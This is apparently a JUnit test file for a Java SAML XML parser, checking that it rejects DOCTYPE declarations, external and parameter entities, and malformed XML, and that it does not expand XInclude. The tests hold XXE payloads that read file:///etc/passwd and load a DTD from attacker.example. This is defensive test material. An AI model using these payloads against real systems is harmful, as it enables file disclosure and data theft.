package cn.tolim.brainid.protocol.saml2.binding;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatExceptionOfType;

import java.nio.charset.StandardCharsets;

import org.junit.jupiter.api.Test;
import org.w3c.dom.Document;

class SamlXmlParserTest {

    private static final String ASSERTION_NAMESPACE = "urn:oasis:names:tc:SAML:2.0:assertion";

    private final SamlXmlParser parser = new SamlXmlParser();

    @Test
    void parsesAPlainSamlDocument() {
        Document document = parser.parse(assertion("<saml:Subject>alice</saml:Subject>"));

        assertThat(document.getDocumentElement().getNamespaceURI()).isEqualTo(ASSERTION_NAMESPACE);
        assertThat(document.getDocumentElement().getAttribute("ID")).isEqualTo("_1");
    }

    @Test
    void rejectsADocumentTypeDeclaration() {
        String xml = "<!DOCTYPE saml:Assertion [<!ENTITY payload \"injected\">]>"
                + "<saml:Assertion xmlns:saml=\"" + ASSERTION_NAMESPACE + "\" ID=\"_1\">"
                + "<saml:Subject>&payload;</saml:Subject></saml:Assertion>";

        assertThatExceptionOfType(SamlXmlException.class)
                .isThrownBy(() -> parser.parse(xml.getBytes(StandardCharsets.UTF_8)))
                .withMessageContaining("not well-formed");
    }

    @Test
    void rejectsAnExternalEntityReference() {
        String xml = "<!DOCTYPE saml:Assertion ["
                + "<!ENTITY payload SYSTEM \"file:///etc/passwd\">]>"
                + "<saml:Assertion xmlns:saml=\"" + ASSERTION_NAMESPACE + "\" ID=\"_1\">"
                + "<saml:Subject>&payload;</saml:Subject></saml:Assertion>";

        assertThatExceptionOfType(SamlXmlException.class)
                .isThrownBy(() -> parser.parse(xml.getBytes(StandardCharsets.UTF_8)));
    }

    @Test
    void rejectsAParameterEntityExpansion() {
        String xml = "<!DOCTYPE saml:Assertion ["
                + "<!ENTITY % remote SYSTEM \"http://attacker.example/entity.dtd\">%remote;]>"
                + "<saml:Assertion xmlns:saml=\"" + ASSERTION_NAMESPACE + "\" ID=\"_1\"/>";

        assertThatExceptionOfType(SamlXmlException.class)
                .isThrownBy(() -> parser.parse(xml.getBytes(StandardCharsets.UTF_8)));
    }

    @Test
    void rejectsXIncludeExpansion() {
        String xml = "<saml:Assertion xmlns:saml=\"" + ASSERTION_NAMESPACE + "\" ID=\"_1\""
                + " xmlns:xi=\"http://www.w3.org/2001/XInclude\">"
                + "<xi:include href=\"file:///etc/passwd\"/></saml:Assertion>";

        Document document = parser.parse(xml.getBytes(StandardCharsets.UTF_8));

        assertThat(document.getDocumentElement().getChildNodes().getLength()).isEqualTo(1);
        assertThat(document.getDocumentElement().getFirstChild().getLocalName()).isEqualTo("include");
    }

    @Test
    void rejectsMalformedXml() {
        assertThatExceptionOfType(SamlXmlException.class)
                .isThrownBy(() -> parser.parse("<saml:Assertion".getBytes(StandardCharsets.UTF_8)));
    }

    private static byte[] assertion(String body) {
        return ("<saml:Assertion xmlns:saml=\"" + ASSERTION_NAMESPACE + "\" ID=\"_1\">" + body
                + "</saml:Assertion>").getBytes(StandardCharsets.UTF_8);
    }
}